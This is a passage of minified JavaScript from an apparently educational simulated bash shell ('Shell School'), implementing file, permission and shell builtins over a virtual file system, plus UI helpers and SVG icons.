Try 'touch --help' for more information.`);let n=0;for(let s of o){let r=e.abs(s);try{let a=e.vfs.tryGet(r,{who:e.who});if(a){if(!e.vfs.can(a,"w",e.who))throw new ne("EACCES");a.m=t.d&&Date.parse(t.d+" UTC")||e.sh.now(),e.vfs.changed("meta",r)}else t.c||e.vfs.write(r,"",e.who)}catch(a){e.err(`touch: cannot touch '${s}': ${a.message}
`),n=1}}return n};L.mkdir=e=>{let[t,o]=X(e,"pvm:",{parents:"p",verbose:"v","mode:":"m"});Je(e,o);let n=0;for(let s of o)try{for(let r of e.vfs.mkdir(e.abs(s),e.who,{parents:t.p,mode:t.m?parseInt(t.m,8):void 0}))t.v&&e.out(`mkdir: created directory '${e.sh.pretty(r)}'
`)}catch(r){Zo(e,"cannot create directory",s,r),e.err("",n=1)}return n};L.rmdir=e=>{let[t,o]=X(e,"pv",{verbose:"v"});Je(e,o);let n=0;for(let s of o)try{e.vfs.rmdir(e.abs(s),e.who),t.v&&e.out(`rmdir: removing directory, '${s}'
`)}catch(r){e.err(`rmdir: failed to remove '${s}': ${r.message}
`),n=1}return n};L.rm=async e=>{let[t,o]=X(e,"rRfivdI",{recursive:"r",force:"f",verbose:"v",interactive:"i","no-preserve-root":"npr"});if(!o.length){if(t.f)return 0;Je(e,o)}let n=t.r||t.R,s=0;for(let r of o){let a=e.abs(r);if(a==="/"||r==="/*")return e.sh.note("rmroot",!!t.npr),t.npr&&e.who.name==="root"?(await e.term?.meltdown?.(),0):(e.err(`rm: it is dangerous to operate recursively on '/'
rm: use --no-preserve-root to override this failsafe
`),1);if(/(^|\/)\.\.?$/.test(r)){e.err(`rm: refusing to remove '.' or '..' directory: skipping '${r}'
`),s=1;continue}try{let l=e.vfs.get(a,{who:e.who,follow:!1});if(l.t==="d"&&!n)if(t.d&&!l.c.size)e.vfs.rmdir(a,e.who);else throw new ne("EISDIR");if(t.i||!t.f&&l.t==="f"&&!e.vfs.can(l,"w",e.who)&&e.term){let d=t.i?`rm: remove ${l.t==="d"?"directory":e.vfs.size(l)?"regular file":"regular empty file"} '${r}'? `:`rm: remove write-protected regular file '${r}'? `;if(!/^y/i.test(await e.term.ask(d)))continue}if(t.v)for(let d of[...e.vfs.descend(a,e.who)].reverse())e.out(`removed ${d.node.t==="d"?"directory ":""}'${r+d.path.slice(a.length)}'
`);e.vfs.tryGet(a,{follow:!1})&&e.vfs.remove(a,e.who,{recursive:n})}catch(l){if(!(l instanceof ne))throw l;if(t.f&&l.code==="ENOENT")continue;Zo(e,"cannot remove",r,l),s=1}}return s};L.unlink=e=>{Je(e,e.args),e.vfs.remove(e.abs(e.args[0]),e.who)};L.cp=e=>Xo(e,(t,o,n)=>e.vfs.copy(t,o,e.who,!!(n.p||n.a)));L.mv=e=>Xo(e,(t,o)=>e.vfs.move(t,o,e.who));L.ln=e=>{let[t,o]=X(e,"sfv",{symbolic:"s",force:"f"});Je(e,o);let n=o[0],s=o[1]??de(n);e.vfs.tryGet(e.abs(s),{who:e.who})?.t==="d"&&(s=s.replace(/\/$/,"")+"/"+de(n));try{t.f&&e.vfs.tryGet(e.abs(s),{follow:!1})&&e.vfs.remove(e.abs(s),e.who),e.vfs.link(t.s?n:e.abs(n),e.abs(s),e.who,{hard:!t.s}),t.v&&e.out(`'${s}' ${t.s?"->":"=>"} '${n}'
`)}catch(r){return e.err(r.code==="EPERM"?`ln: ${n}: hard link not allowed for directory
`:`ln: failed to ${r.code==="ENOENT"?"access":"create "+(t.s?"symbolic":"hard")+" link"} '${r.code==="ENOENT"?n:s}': ${r.message}
`),1}};L.readlink=e=>{let[t,o]=X(e,"fn"),n=e.abs(o[0]??""),s=e.vfs.tryGet(n,{follow:!1});if(t.f)return e.out(e.vfs.real(n)+`
`),0;if(s?.t!=="l")return 1;e.out(s.target+`
`)};L.realpath=e=>{Je(e,e.args);let t=0;for(let o of e.args)try{e.out(e.vfs.real(e.abs(o),{who:e.who})+`
`)}catch(n){e.err(`realpath: ${o}: ${n.message}
`),t=1}return t};L.basename=e=>{Je(e,e.args);let t=de(e.args[0].replace(/\/+$/,"")||"/"),o=e.args[1];o&&t.endsWith(o)&&t!==o&&(t=t.slice(0,-o.length)),e.out(t+`
`)};L.dirname=e=>{Je(e,e.args);let t=e.args[0].replace(/\/+$/,"");e.out((t.includes("/")?xe(t):".")+`
`)};L.mktemp=e=>{let[t]=X(e,"d"),o="/tmp/tmp."+Array.from({length:10},()=>"abcdefghijkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789"[Math.floor(Math.random()*56)]).join("");t.d?e.vfs.mkdir(o,e.who,{mode:448}):e.vfs.write(o,"",e.who,{mode:384}),e.out(o+`
`)};L.shred=e=>{let[t,o]=X(e,"uvzn:");Je(e,o);for(let n of o){let s=e.abs(n),r=e.vfs.get(s,{who:e.who});if(t.v)for(let a=1;a<=+(t.n??3);a++)e.err(`shred: ${n}: pass ${a}/${t.n??3} (random)...
`);e.vfs.write(s,Array.from({length:e.vfs.size(r)},()=>String.fromCharCode(Math.random()*256)).join(""),e.who,{bin:!0}),t.u&&e.vfs.remove(s,e.who)}};en=(e,t,o,n)=>{let s=e.abs(t);if(!o.R)return n(s,e.vfs.get(s,{who:e.who}));for(let r of e.vfs.descend(s,e.who))r.node.t!=="l"&&n(r.path,r.node)};L.chmod=e=>{let t=e.args.filter(r=>/^-[Rvcf]+$/.test(r)||r.startsWith("--")).join(""),o=e.args.filter(r=>!(/^-[Rvcf]+$/.test(r)||r.startsWith("--"))),n={R:/R|recursive/.test(t),v:/v/.test(t.replace("recursive",""))};if(o.length<2)throw new Q(`chmod: missing operand${o.length?` after '${o[0]}'`:""}
Try 'chmod --help' for more information.`);let s=0;for(let r of o.slice(1))try{en(e,r,n,(a,l)=>{let d=Qo(o[0],l,e.vfs.umask);if(d==null)throw new Q(`chmod: invalid mode: '${o[0]}'
Try 'chmod --help' for more information.`);let c=l.mode;e.vfs.chmod(a,d,e.who),n.v&&e.out(`mode of '${e.sh.pretty(a)}' ${c===d?"retained as":"changed from "+c.toString(8).padStart(4,"0")+" ("+Ce({...l,mode:c}).slice(1)+") to"} ${d.toString(8).padStart(4,"0")} (${Ce(l).slice(1)})
`)})}catch(a){if(!(a instanceof ne))throw a;e.err(a.code==="EPERM"?`chmod: changing permissions of '${r}': ${a.message}
`:`chmod: cannot access '${r}': ${a.message}
`),s=1}return s};L.chown=e=>{let[t,o]=X(e,"Rv",{recursive:"R"});if(o.length<2)throw new Q(`${e.name}: missing operand${o.length?` after '${o[0]}'`:""}
Try '${e.name} --help' for more information.`);let[n,s]=e.name==="chgrp"?["",o[0]]:o[0].split(/[:.]/),r=e.sh.users._groups??{};if(n&&!e.sh.users[n])return e.err(`chown: invalid user: '${o[0]}'
`),1;if(s&&!(s in r))return e.err(`${e.name}: invalid group: '${o[0]}'
`),1;s===""&&n&&(s=e.sh.users[n].group);let a=0;for(let l of o.slice(1))try{en(e,l,t,d=>e.vfs.chown(d,n,s,e.who))}catch(d){if(!(d instanceof ne))throw d;e.err(d.code==="EPERM"?`${e.name}: changing ${n?"ownership":"group"} of '${l}': ${d.message}
`:`${e.name}: cannot access '${l}': ${d.message}
`),a=1}return a};L.chgrp=L.chown;L.umask=e=>{let t=e.args[0];if(!t)return e.out(e.vfs.umask.toString(8).padStart(4,"0")+`
`),0;if(t==="-S"){let o=511&~e.vfs.umask;return e.out(["u","g","o"].map((n,s)=>`${n}=${["r","w","x"].filter((r,a)=>o>>(2-s)*3&4>>a).join("")}`).join(",")+`
`),0}if(!/^[0-7]{1,4}$/.test(t))return e.err(`bash: umask: ${t}: octal number out of range
`),1;e.vfs.umask=parseInt(t,8)};po=e=>e.replace(/\\(n|t|r|a|b|e|\\|0?[0-7]{1,3}|x[0-9a-fA-F]{1,2})/g,(t,o)=>({n:`
`,t:"	",r:"\r",a:"",b:"\b",e:"\x1B","\\":"\\"})[o]??String.fromCharCode(o[0]==="x"?parseInt(o.slice(1),16):parseInt(o,8)));L.echo=e=>{let t=[...e.args],o=!0,n=!1;for(;/^-[neE]+$/.test(t[0]??"");){let r=t.shift();r.includes("n")&&(o=!1),r.includes("e")&&(n=!0)}let s=t.join(" ");e.out((n?po(s):s)+(o?`
`:""))};L.printf=e=>{if(!e.args.length)return e.err(`printf: usage: printf [-v var] format [arguments]
`),2;e.out(tn(e.args[0],e.args.slice(1)))};L.true=()=>0;L[":"]=()=>0;L.false=()=>1;L.export=e=>{if(!e.args.length||e.args[0]==="-p"){e.out([...e.sh.exported].sort().map(t=>`declare -x ${t}="${e.sh.vars[t]??""}"
`).join(""));return}for(let t of e.args){let o=t.indexOf("="),n=o<0?t:t.slice(0,o);if(!/^[A-Za-z_]\w*$/.test(n))return e.err(`bash: export: \`${t}': not a valid identifier
`),1;o>=0&&e.sh.set(n,t.slice(o+1)),e.sh.exported.add(n),e.sh.note("exported",n)}};L.local=e=>{for(let t of e.args){let o=t.indexOf("=");o>0&&e.sh.set(t.slice(0,o),t.slice(o+1))}};L.unset=e=>{for(let t of e.args.filter(o=>o!=="-v"&&o!=="-f"))delete e.sh.vars[t],delete e.sh.funcs[t],e.sh.exported.delete(t)};L.set=e=>{if(!e.args.length)e.out(Object.entries(e.sh.vars).sort().map(([t,o])=>`${t}=${/[\s$"']/.test(o)?`'${o}'`:o}
`).join(""));else if(e.args[0]==="--")e.sh.pos=e.args.slice(1);else{let t=e.sh.flags??={};for(let o=0;o<e.args.length;o++){let n=e.args[o];if(!/^[-+]/.test(n)){e.sh.pos=e.args.slice(o);break}if(/^[-+]o$/.test(n)){o++;continue}for(let s of n.slice(1))t[s]=n[0]==="-"}}};L.bash=async e=>{let t={forced:!0},o=[...e.args],n=null;for(;o.length&&/^-[a-z]/.test(o[0]);){let l=o.shift().slice(1);for(let d of l)if(d==="c")n=o.shift()??"";else if("xeuvn".includes(d))t[d]=!0;else if(!"il".includes(d))return e.err(`bash: -${d}: invalid option
`),2}if(o[0]==="--version")return e.out(`GNU bash, version 5.2.21(1)-release (x86_64-pc-linux-gnu)
`),0;if(n!==null)return e.sh.script(n,o[0]??"bash",o.slice(1),e.io,"bash -c",t);if(o.length){let l=e.abs(o[0]),d;try{d=e.vfs.get(l,{who:e.who})}catch(h){return e.err(`bash: ${o[0]}: ${h.message}
`),127}if(d.t==="d")return e.err(`bash: ${o[0]}: Is a directory
`),126;let c=e.vfs.read(l,e.who);return e.sh.note("read",l),d.bin?(e.err(`${o[0]}: ${o[0]}: cannot execute binary file
`),126):t.n?e.sh.checkSyntax(c,o[0],e.io):e.sh.script(c,o[0],o.slice(1),e.io,l,t)}if(e.io.in!=null&&!e.tty)return e.sh.script(e.io.in,"bash",[],e.io,"bash",t);if(e.io.in)return e.sh.script(e.io.in,"bash",[],e.io,"bash",t);let s=e.sh.cwd,r=Object.fromEntries([...e.sh.exported].map(l=>[l,e.sh.vars[l]])),a=e.sh.user.name;return e.sh.pushFrame("bash",()=>{e.sh.login(a),e.sh.cwd=s,Object.assign(e.sh.vars,r);for(let l of Object.keys(r))e.sh.exported.add(l);e.sh.vars.PWD=s}),0};L.sh=L.dash=L.bash;L.env=async e=>{let t=[...e.args],o={...e.sh.vars};for(;/^\w+=/.test(t[0]??"");){let n=t.shift();e.sh.set(n.split("=")[0],n.slice(n.indexOf("=")+1)),e.sh.exported.add(n.split("=")[0])}if(t.length){let n=await e.sh.invoke(t,e.io);return e.sh.vars=o,n}e.out([...e.sh.exported].map(n=>`${n}=${e.sh.get(n)}
`).join("")),e.sh.vars=o};L.printenv=e=>{if(!e.args.length)return L.env(e);let t=0;for(let o of e.args)e.sh.exported.has(o)?e.out(e.sh.get(o)+`
`):t=1;return t};L.alias=e=>{let t=e.sh.aliases;if(!e.args.length){e.out(Object.entries(t).sort().map(([n,s])=>`alias ${n}='${s}'
`).join(""));return}let o=0;for(let n of e.args){let s=n.indexOf("=");s>0?(t[n.slice(0,s)]=n.slice(s+1),e.sh.note("alias-set",n.slice(0,s))):t[n]!==void 0?e.out(`alias ${n}='${t[n]}'
`):(e.err(`bash: alias: ${n}: not found
`),o=1)}return o};L.unalias=e=>{if(e.args[0]==="-a"){e.sh.aliases={};return}for(let t of e.args){if(e.sh.aliases[t]===void 0)return e.err(`bash: unalias: ${t}: not found
`),1;delete e.sh.aliases[t]}};L.history=e=>{if(e.args[0]==="-c"){e.sh.history.length=0;return}let t=+e.args[0]||1e9,o=e.sh.history;e.out(o.map((n,s)=>`${String(s+1).padStart(5)}  ${n}
`).slice(-t).join(""))};L.type=e=>{let[t,o]=X(e,"at"),n=0;for(let s of o){let r=e.sh.aliases[s],a=e.sh.find(s);r!==void 0?e.out(t.t?`alias
`:`${s} is aliased to \`${r}'
`):!a||a.kind==="path"&&!e.vfs.exists(a.path)?(e.err(`bash: type: ${s}: not found
`),n=1):e.out(t.t?{builtin:"builtin",func:"function",path:"file"}[a.kind]+`
`:a.kind==="builtin"?`${s} is a shell builtin
`:a.kind==="func"?`${s} is a function
`:`${s} is ${a.path}
`)}return n};L.command=async e=>{let[t,o]=X(e,"vV",{},{stopAtFirst:!0});if(t.v||t.V){let n=e.sh.find(o[0]);return n?(e.out((n.path??o[0])+`
`),0):1}return e.sh.invoke(o,e.io)};L.which=e=>{let[,t]=X(e,"a"),o=0;for(let n of t){let s=e.sh.vars.PATH.split(":").map(r=>r+"/"+n).find(r=>{let a=e.vfs.tryGet(r);return a?.t==="f"&&e.vfs.can(a,"x",e.who)});s?e.out(s+`
`):o=1}return o};L.whereis=e=>{for(let t of e.args)e.out(`${t}:${["/usr/bin/","/usr/sbin/","/usr/local/bin/","/etc/"].map(o=>o+t).filter(o=>e.vfs.exists(o)).map(o=>" "+o).join("")}${ke[t]?` /usr/share/man/man1/${t}.1.gz`:""}
`)};L.exit=e=>e.exit(+(e.args[0]??e.sh.code)||0);L.logout=L.exit;L.return=e=>e.loop("return",+(e.args[0]??e.sh.code));L.break=e=>e.loop("break");L.continue=e=>e.loop("continue");L.shift=e=>{e.sh.pos=e.sh.pos.slice(+(e.args[0]??1))};L.eval=e=>e.sub(e.args.join(" "));L.source=async e=>{if(!e.args[0])return e.err(`bash: source: filename argument required
`),2;let t=e.abs(e.args[0]),o=e.vfs.read(t,e.who);return e.sh.note("sourced",t),e.sub(o)};L["."]=L.source;L.read=async e=>{let[t,o]=X(e,"rp:sn:t:"),n;if(e.io.feed){if(!e.io.feed.s)return 1;let a=e.io.feed.s.indexOf(`
`);n=a<0?e.io.feed.s:e.io.feed.s.slice(0,a),e.io.feed.s=a<0?"":e.io.feed.s.slice(a+1)}else if(e.stdin!=null){if(!e.stdin)return 1;n=e.stdin.split(`
`)[0]}else n=await e.term.ask(t.p??"",{secret:!!t.s});let s=o.length?o:["REPLY"],r=n.trim().split(/\s+/);s.forEach((a,l)=>e.sh.set(a,l===s.length-1?s.length===1?n.trim():r.slice(l).join(" "):r[l]??""))};L.test=e=>+!rt(e.args,e);L["["]=e=>e.args.at(-1)!=="]"?(e.err("bash: [: missing `]'\n"),2):+!rt(e.args.slice(0,-1),e);L.help=e=>{if(e.args[0])return L.man(e);let t=[...st].filter(o=>/^[a-z]/.test(o)&&!o.includes("_")).sort();e.out(`Shell School bash, a simulated shell. These commands are built in:

${Rt(t.map(o=>({s:"  "+o,w:o.length+2})),e.term?.cols??80)}
Try 'man ls' for a manual page, 'type cd' to see what a command is,
or open the Command Guide app for every command with examples.
`)};L.sleep=async e=>{if(!e.args.length)throw new Q(`sleep: missing operand
Try 'sleep --help' for more information.`);let t=/^(\d*\.?\d+)([smhd]?)$/.exec(e.args[0]);if(!t)throw new Q(`sleep: invalid time interval '${e.args[0]}'
Try 'sleep --help' for more information.`);await e.wait(+t[1]*({m:60,h:3600,d:86400}[t[2]]??1)*1e3)};L.seq=e=>{let[t,o]=X({...e,args:e.args.map(c=>/^-\d/.test(c)?"\0"+c:c)},"s:w",{}),n=o.map(c=>Number(c.replace("\0","")));if(!n.length||n.some(Number.isNaN))throw new Q(n.length?`seq: invalid floating point argument: '${o[n.findIndex(Number.isNaN)]}'`:"seq: missing operand");let[s,r,a]=n.length===1?[1,1,n[0]]:n.length===2?[n[0],1,n[1]]:n,l=[];for(let c=s;(r>0?c<=a+1e-9:c>=a-1e-9)&&(l.push(String(+c.toFixed(10))),!(l.length>1e5||!r));c+=r);let d=t.w?Math.max(...l.map(c=>c.length)):0;l.length&&e.out(l.map(c=>c.padStart(d,"0")).join(t.s??`
`)+`
`)};L.yes=async e=>{let t=(e.args.join(" ")||"y")+`
`;if(!e.tty){e.out(t.repeat(2e3));return}for(;;)e.out(t.repeat(4)),await e.wait(30)};L.man=async e=>{let[t,o]=X(e,"kf");if(t.f&&o.length)return L.whatis({...e,args:o});if(!o.length)return e.out(`What manual page do you want?
For example, try 'man man'.
`),1;if(t.k){let r=o[0].toLowerCase(),a=Object.entries(ke).filter(([l,d])=>l.includes(r)||d.sum.toLowerCase().includes(r));return a.length?(e.out(a.map(([l,d])=>`${l} (${d.sec??1})`.padEnd(21)+`- ${d.sum}
`).join("")),0):(e.out(`${o[0]}: nothing appropriate.
`),16)}let n=/^\d$/.test(o[0])?o[1]:o[0],s=on(n);if(!s)return e.err(`No manual entry for ${n}
`),16;e.sh.note("man",n),e.tty?await e.term.pager(s,{title:`Manual page ${n}(${ke[n].sec??1})`,man:!0}):e.out(s.replace(/\x1b\[[\d;]*m/g,""))};L.apropos=e=>L.man({...e,args:["-k",...e.args]});L.whatis=e=>{let t=0;for(let o of e.args)ke[o]?e.out(`${o} (${ke[o].sec??1})`.padEnd(21)+`- ${ke[o].sum}
`):(e.err(`${o}: nothing appropriate.
`),t=16);return t}});var rs="http://www.w3.org/2000/svg";function i(e,t,...o){let[n,...s]=e.split("."),r=document.createElement(n||"div");return s.length&&(r.className=s.join(" ")),No(r,t,o)}function oe(e,t,...o){return No(document.createElementNS(rs,e),t,o)}function No(e,t,o){for(let[n,s]of Object.entries(t??{}))if(!(s==null||s===!1))if(n.startsWith("on"))e.addEventListener(n.slice(2).toLowerCase(),s);else if(n==="style"&&typeof s=="object")for(let[r,a]of Object.entries(s))r.startsWith("--")?e.style.setProperty(r,a):e.style[r]=a;else n==="html"?e.innerHTML=s:n==="class"?e.setAttribute("class",[e.getAttribute("class"),s].filter(Boolean).join(" ")):n in e&&!(e instanceof SVGElement)&&!["list","form"].includes(n)?e[n]=s:e.setAttribute(n,s===!0?"":s);return ro(e,o),e}function ro(e,t){for(let o of[t].flat(1/0))o!=null&&o!==!1&&e.append(o instanceof Node?o:String(o));return e}var K=e=>(e.replaceChildren(),e),He=(e,t,o)=>Math.max(t,Math.min(o,e)),ve=()=>matchMedia("(prefers-reduced-motion: reduce)").matches,as="cubic-bezier(.2,.85,.25,1)";function he(e,t,o){return e.animate?e.animate(t,{duration:ve()?1:o.duration??200,easing:o.easing??as,fill:o.fill??"none",delay:ve()?0:o.delay??0}).finished.catch(()=>{}):Promise.resolve()}var Se=()=>innerWidth<900;function $e(e,{move:t,end:o,start:n,threshold:s=3,cursor:r}){if(e.button)return;let a=e.clientX,l=e.clientY,d=!1,c=e.pointerId,h=i("div.shield",{style:{cursor:r??"grabbing"}}),p=m=>{if(m.pointerId!==c)return;let f=m.clientX-a,w=m.clientY-l;if(!d){if(Math.hypot(f,w)<s)return;d=!0,document.body.append(h),n?.(m)}m.preventDefault(),t(f,w,m)},u=m=>{m.pointerId===c&&(removeEventListener("pointermove",p),removeEventListener("pointerup",u),removeEventListener("pointercancel",u),h.remove(),o?.(m,d))};addEventListener("pointermove",p,{passive:!1}),addEventListener("pointerup",u),addEventListener("pointercancel",u)}var is={close:'<path d="M6 6l12 12M18 6L6 18"/>',min:'<path d="M6 12h12"/>',max:'<rect x="6" y="6" width="12" height="12" rx="1.5"/>',restore:'<rect x="5" y="8.5" width="10.5" height="10.5" rx="1.5"/><path d="M9 5.5h8.5A1.5 1.5 0 0 1 19 7v8.5"/>',back:'<path d="M14.5 6l-6 6 6 6"/>',fwd:'<path d="M9.5 6l6 6-6 6"/>',up:'<path d="M12 18V7M7 11.5L12 6.5l5 5"/>',check:'<path d="M5 12.5l4.5 4.5L19 7.5"/>',chev:'<path d="M7 10l5 5 5-5"/>',search:'<circle cx="11" cy="11" r="6"/><path d="M20 20l-4.5-4.5"/>',bulb:'<path d="M9 17.5h6M10 20.5h4M8 13.6a5.5 5.5 0 1 1 8 0c-.7.7-1 1.4-1 2.4H9c0-1-.3-1.7-1-2.4z"/>',reset:'<path d="M4.5 12a7.5 7.5 0 1 0 2.4-5.5M4.5 4.5v4h4"/>',sound:'<path d="M5 9.5v5h3l4 3.5V6L8 9.5H5zM15.5 9a4.2 4.2 0 0 1 0 6M18 6.5a8 8 0 0 1 0 11"/>',mute:'<path d="M5 9.5v5h3l4 3.5V6L8 9.5H5zM16 10l4.5 4.5M20.5 10L16 14.5"/>',full:'<path d="M5 9.5V5h4.5M19 9.5V5h-4.5M5 14.5V19h4.5M19 14.5V19h-4.5"/>',sun:'<circle cx="12" cy="12" r="3.8"/><path d="M12 3v2M12 19v2M3 12h2M19 12h2M5.6 5.6l1.4 1.4M17 17l1.4 1.4M5.6 18.4L7 17M17 7l1.4-1.4"/>',moon:'<path d="M20 13.5A8 8 0 1 1 10.5 4a6.3 6.3 0 0 0 9.5 9.5z"/>',book:'<path d="M4.5 5.5c2.5-1 5-.8 7.5.8 2.5-1.6 5-1.8 7.5-.8v13c-2.5-1-5-.8-7.5.8-2.5-1.6-5-1.8-7.5-.8zM12 6.5v12.5"/>',target:'<circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3.5"/>',quiz:'<path d="M9 9.2a3 3 0 1 1 4.3 2.7c-.9.5-1.3 1-1.3 2M12 17.2v.1"/><circle cx="12" cy="12" r="8.5"/>',panel:'<rect x="4" y="5" width="16" height="14" rx="2"/><path d="M10 5v14"/>',flag:'<path d="M6 20.5V4.5M6 5c4-2 7 2 12 0v8c-5 2-8-2-12 0"/>',play:'<path d="M8 5.5v13l10.5-6.5z"/>',pause:'<path d="M8.5 6v12M15.5 6v12"/>',step:'<path d="M6 5.5v13L15 12zM18 5.5v13"/>',stop:'<rect x="7" y="7" width="10" height="10" rx="1"/>',plus:'<path d="M12 6v12M6 12h12"/>',trash:'<path d="M5.5 7.5h13M10 7V5h4v2M7.5 7.5l.8 11.5h7.4l.8-11.5M10.5 11v5M13.5 11v5"/>',wifi:'<path d="M4 10a12 12 0 0 1 16 0M7 13.3a7.5 7.5 0 0 1 10 0M10 16.5a3 3 0 0 1 4 0"/>',lock:'<rect x="6" y="11" width="12" height="8.5" rx="1.5"/><path d="M8.5 11V8a3.5 3.5 0 0 1 7 0v3"/>',out:'<path d="M10 5H5.5v13.5H19V14M13.5 5H19v5.5M19 5l-8 8"/>',clock:'<circle cx="12" cy="12" r="8"/><path d="M12 7.5V12l3 2"/>',power:'<path d="M12 4v8M7.5 6.7a7 7 0 1 0 9 0"/>',grid:'<rect x="5" y="5" width="5.5" height="5.5" rx="1"/><rect x="13.5" y="5" width="5.5" height="5.5" rx="1"/><rect x="5" y="13.5" width="5.5" height="5.5" rx="1"/><rect x="13.5" y="13.5" width="5.5" height="5.5" rx="1"/>',dl:'<path d="M12 4.5v10M7.5 10.5l4.5 4.5 4.5-4.5M5 19h14"/>',ul:'<path d="M12 15V5M7.5 9L12 4.5 16.5 9M5 19h14"/>',rabbit:'<path d="M9 10C7.5 7 7.3 3.5 8.8 3.3c1.5-.2 2.2 3 2.4 5.7M13 9c.3-3 1.3-5.9 2.7-5.5 1.4.4.8 4-.8 6.6M6.5 15.2c0-3.3 2.4-6 5.6-6s5.4 2.7 5.4 6-2.3 5.3-5.4 5.3-5.6-2-5.6-5.3zM10 14.2v.1M14 14.2v.1M11.2 16.8l.9.7.8-.7"/>'},ae=(e,t=18)=>i("span.i",{html:`<svg viewBox="0 0 24 24" width="${t}" height="${t}" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${is[e]??""}</svg>`}),be="#fff",Wo={terminal:["#1b2421","#0c1210",'<path d="M13 16l8 8-8 8" fill="none" stroke="#34e27a" stroke-width="4" stroke-linecap="round" stroke-linejoin="round"/><path d="M25 33h10" stroke="#4fc3f7" stroke-width="4" stroke-linecap="round"/>'],files:["#ffd36b","#f0a92e",'<path d="M10 16a2 2 0 0 1 2-2h8l3 4h13a2 2 0 0 1 2 2v13a2 2 0 0 1-2 2H12a2 2 0 0 1-2-2z" fill="#fff6dc"/><path d="M10 22h28v11a2 2 0 0 1-2 2H12a2 2 0 0 1-2-2z" fill="#fff"/>'],editor:["#7db7ff","#3b78d8",`<rect x="13" y="10" width="22" height="28" rx="2.5" fill="${be}"/><path d="M17 17h14M17 22h14M17 27h9" stroke="#3b78d8" stroke-width="2.2" stroke-linecap="round"/><path d="M36 21l3 3-9 9-4 1 1-4z" fill="#ffc14d"/>`],taskmgr:["#4bc6b9","#1f8a83",`<rect x="10" y="13" width="28" height="22" rx="2.5" fill="${be}"/><path d="M13 27l5-1 3-7 4 11 3-6 2 3h5" fill="none" stroke="#1f8a83" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>`],hex:["#b79bff","#6f4fd0",`<path d="M24 9l12 7v15l-12 7-12-7V16z" fill="${be}"/><text x="24" y="28.5" font-family="JetBrains Mono,monospace" font-weight="700" font-size="11" text-anchor="middle" fill="#6f4fd0">0x</text>`],bits:["#ff9f8a","#dc5a48",`<rect x="10" y="18" width="13" height="13" rx="6.5" fill="${be}"/><rect x="25" y="18" width="13" height="13" rx="6.5" fill="#7d2218"/><circle cx="16.5" cy="24.5" r="3.5" fill="#dc5a48"/><circle cx="31.5" cy="24.5" r="3.5" fill="${be}"/>`],builder:["#8fd694","#3a9a5a",`<rect x="12" y="12" width="24" height="24" rx="2.5" fill="#1d5a36"/><rect x="18" y="18" width="12" height="12" rx="1.5" fill="${be}"/><path d="M15 15h1M15 33h1M32 15h1M32 33h1M21 14v2M27 14v2M21 32v2M27 32v2M14 21h2M14 27h2M32 21h2M32 27h2" stroke="#ffd36b" stroke-width="2" stroke-linecap="round"/>`],cpu:["#6f8cff","#3247b8",`<rect x="14" y="14" width="20" height="20" rx="3" fill="${be}"/><rect x="19" y="19" width="10" height="10" rx="1.5" fill="#3247b8"/><path d="M19 9v4M24 9v4M29 9v4M19 35v4M24 35v4M29 35v4M9 19h4M9 24h4M9 29h4M35 19h4M35 24h4M35 29h4" stroke="${be}" stroke-width="2.2" stroke-linecap="round"/>`],cache:["#ffb35c","#d9731a",`<rect x="20" y="10" width="8" height="6" rx="1.5" fill="${be}"/><rect x="16" y="18" width="16" height="6" rx="1.5" fill="#fff" opacity=".9"/><rect x="12" y="26" width="24" height="6" rx="1.5" fill="#fff" opacity=".75"/><rect x="8" y="34" width="32" height="5" rx="1.5" fill="#fff" opacity=".5"/>`],memory:["#ff86b0","#c93a72",`<rect x="9" y="16" width="30" height="15" rx="2" fill="${be}"/><path d="M14 20v7M20 20v7M26 20v7M32 20v7" stroke="#c93a72" stroke-width="3.5"/><path d="M12 31v4M17 31v4M22 31v4M27 31v4M32 31v4M36 31v4" stroke="${be}" stroke-width="2"/>`],sched:["#59d0e8","#1b87ab",`<circle cx="24" cy="24" r="14" fill="${be}"/><path d="M24 24V10a14 14 0 0 1 12.1 21z" fill="#ffc14d"/><path d="M24 24l12.1 7A14 14 0 0 1 12 31z" fill="#1b87ab"/>`],trace:["#a4d65e","#5b9622",`<path d="M10 16h28M10 24h28M10 32h28" stroke="${be}" stroke-width="2.6" stroke-linecap="round"/><circle cx="17" cy="16" r="3.6" fill="#24430a"/><circle cx="30" cy="24" r="3.6" fill="#24430a"/><circle cx="22" cy="32" r="3.6" fill="#ffd36b"/>`],disk:["#aab8c5","#5e7387",`<rect x="11" y="10" width="26" height="28" rx="3" fill="${be}"/><circle cx="24" cy="21.5" r="8" fill="#5e7387"/><circle cx="24" cy="21.5" r="2.5" fill="${be}"/><path d="M15 33.5h8" stroke="#5e7387" stroke-width="2.2" stroke-linecap="round"/><circle cx="32" cy="33.5" r="1.6" fill="#34c26a"/>`],perms:["#ffd36b","#d08a10",`<path d="M24 9l12 4v9c0 8-5 13-12 16-7-3-12-8-12-16v-9z" fill="${be}"/><path d="M19 24l4 4 7-8" fill="none" stroke="#d08a10" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>`],guide:["#5fe39a","#1aa35d",`<path d="M10 13c5-2 10-1.5 14 1.5 4-3 9-3.5 14-1.5v21c-5-2-10-1.5-14 1.5-4-3-9-3.5-14-1.5z" fill="${be}"/><path d="M24 14.5V35" stroke="#1aa35d" stroke-width="2"/><path d="M14 19l3 2.5-3 2.5M28.5 20h6M28.5 25h6" fill="none" stroke="#1aa35d" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>`],report:["#ff8f6b","#d2502a",`<rect x="13" y="11" width="22" height="27" rx="2.5" fill="${be}"/><rect x="18.5" y="8.5" width="11" height="6" rx="2" fill="#7a2a12"/><path d="M17.5 21l2 2 3-3.5M17.5 29l2 2 3-3.5M26 22h5.5M26 30h5.5" fill="none" stroke="#d2502a" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/>`],weather:["#7cc8ff","#2f7fd6",`<circle cx="19" cy="19" r="6.5" fill="#ffd34d"/><path d="M17 34a6 6 0 0 1 .5-12 8.5 8.5 0 0 1 16 2.5A5 5 0 0 1 33 34z" fill="${be}"/>`],ram:["#ff5d8f","#7d3cff",`<path d="M27 8L13 26h9l-3 14 16-20h-9z" fill="#ffe14d" stroke="${be}" stroke-width="1.5" stroke-linejoin="round"/>`],bin:["#dfe6e3","#a9b6b1",`<path d="M14 16h20l-2 